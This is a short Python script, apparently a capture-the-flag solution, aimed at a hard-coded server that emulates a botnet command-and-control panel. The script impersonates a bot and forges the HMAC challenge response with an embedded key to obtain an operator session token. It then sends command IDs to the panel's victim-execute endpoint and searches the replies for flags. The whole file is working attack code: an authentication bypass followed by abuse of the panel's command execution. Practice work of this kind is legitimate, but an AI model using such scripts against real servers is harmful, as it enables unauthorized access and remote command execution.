#!/usr/bin/env python3
import hashlib, hmac, json, re, subprocess, time
C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
CFG = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')
def req(method,p,obj=None,form=None,tok=None):
    cmd=['curl','-sS','-m','15','-A',UA,'-X',method,C+p,'-H','Accept: application/json,*/*']
    if tok: cmd+=['-H','Authorization: Bearer '+tok]
    if obj is not None: cmd+=['-H','Content-Type: application/json','-d',json.dumps(obj)]
    if form is not None: cmd+=['-H','Content-Type: application/x-www-form-urlencoded','--data',form]
    return subprocess.run(cmd,capture_output=True,text=True,errors='replace').stdout
reg=json.loads(req('POST','/api/register',{'bot_id':'tb01'})); ch=reg['challenge']
auth=json.loads(req('POST','/api/auth',{'bot_id':'tb01','challenge':ch,'response':hmac.new(CFG,bytes.fromhex(ch),hashlib.sha256).hexdigest()}))
panel,tok=auth['operator_panel'],auth['session_token']
for cid in ['0x01','0x02','0x03','0x04','0x05','0x42','0x99']:
    o=req('POST',panel+'/victim/tb01/execute',form='cmd_id='+cid,tok=tok)
    hits=FLAG.findall(o)
    print(cid, 'длина', len(o), 'флаги', hits, '|', o[:120].replace('\n',' '))
    if hits:
        for h in hits: print('!!! ФЛАГ:', h)
    time.sleep(0.3)
